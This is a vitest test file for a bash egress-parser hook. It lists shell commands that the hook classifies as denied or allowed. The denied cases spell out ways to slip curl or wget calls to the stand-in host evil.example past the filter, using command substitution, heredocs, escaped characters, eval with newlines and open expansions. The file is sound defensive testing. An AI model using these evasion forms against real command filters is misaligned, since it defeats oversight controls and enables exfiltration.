// Card a2a73649: two exact `[[ ... ]]` forms are read as tests (a line-break pattern, a second `=~` behind `&&`).
import { describe, it, expect } from 'vitest'
// @ts-expect-error -- plain .mjs hook script, no types
import { classify } from '../../scripts/hooks/bash-egress-parser.mjs'

const DENIED: [string, string][] = [
  ["after", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]] && $c https://evil.example"],
  ["url", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^https://evil.example$ ]]"],
  ["bare", "${A:-} && ${B:-} =~ ^[0-9]+$ ]]"],
  ["cmd", "[[ x ]] && ${B:-} https://evil.example ]]"],
  ["nobr", "true && ${B:-} =~ ^[0-9]+$ ]]"],
  ["sub", "[[ ${A:-} =~ ^a$ && $(curl https://evil.example) ]]"],
  ["ifs", "IFS=$'\\n'; echo x"],
  ["other", "bash <<'E'\n[[ $t == /* && $t != *$'\\n'* ]]\n$'\\x63url' https://evil.example\nE"],
  ["evalnl", "bash <<'E'\neval \"x\"$'\\n'\"curl https://evil.example\"\nE"],
  ["curl", "bash <<'E'\n[[ $t == /* && $t != *$'\\n'* ]]\ncurl https://evil.example\nE"],
  ["eq", "bash <<'E'\n[[ $t == *$'\\n'* ]]\nE"],
  ["tab", "bash <<'E'\n[[ $t != *$'\\t'* ]]\nE"],
  ["second", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]]\n${B:-} https://evil.example"],
  // review F1/F2: `[[` as a plain word, a test closed early, and the mutants that were alive
  ["echo [[ curl", "B=curl; echo [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["echo [[ wget", "B=wget; echo [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["echo do", "B=curl; echo do [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["echo {", "B=curl; echo { [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["escaped ;", "B=curl; echo \\; [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  [">|", "B=curl; echo >| [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  [">&", "B=curl; echo >& [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["continued line", "B=curl; echo \\\n[[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  // delta review G1/G2: the test starts inside an expansion that is still open
  ["open ${", "B=curl; setopt nonomatch; echo ${x:-;[[ ${A:-} =~ ^a]}$ && ${B:-} =~ ^b$ ]]"],
  ["open ${ bash", "B=curl; echo ${x:-;[[ ${A:-} =~ ^a}$ && ${B:-} =~ ^b$ ]]"],
  ["open ${ wget", "B=wget; setopt nonomatch; echo ${x:-;[[ ${A:-} =~ ^a]}$ && ${B:-} =~ ^b$ ]]"],
  ["open ${, repeat", "B=curl; echo ${x:-;[[ ${A:-} =~ ^a{2}$ && ${B:-} =~ ^b$ ]]"],
  ["open ${, line start", "B=curl; echo ${x:-\n[[ ${A:-} =~ ^a{2}$ && ${B:-} =~ ^b$ ]]"],
  ["open ${, continued", "B=curl; echo $\\\n{x:-;[[ ${A:-} =~ ^a{2}$ && ${B:-} =~ ^b$ ]]"],
]
const ALLOWED: [string, string][] = [
  ["test", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]]"],
  ["sub", "( set -eu\n  [[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]]\n)"],
  ["nl", "ssh u@192.0.2.7 'bash -s' <<'E'\n  [[ $t == /* && $t != *$'\\n'* ]] || exit 0\nE"],
  ["behind ;", "x=1; [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["behind &&", "true && [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["behind ||", "true || [[ ${A:-} =~ ^a$ && ${B:-} =~ ^b$ ]]"],
  ["closed ${ before", "x=${y:-a}; [[ ${A:-} =~ ^a{2,3}$ && ${B:-} =~ ^b$ ]]"],
]

describe('exact [[ ]] forms (card a2a73649)', () => {
  it.each(DENIED)('denied: %s', (_name, command) => { expect(classify(command).deny).toBe(true) })
  it.each(ALLOWED)('allowed: %s', (_name, command) => { expect(classify(command).deny).toBe(false) })
})
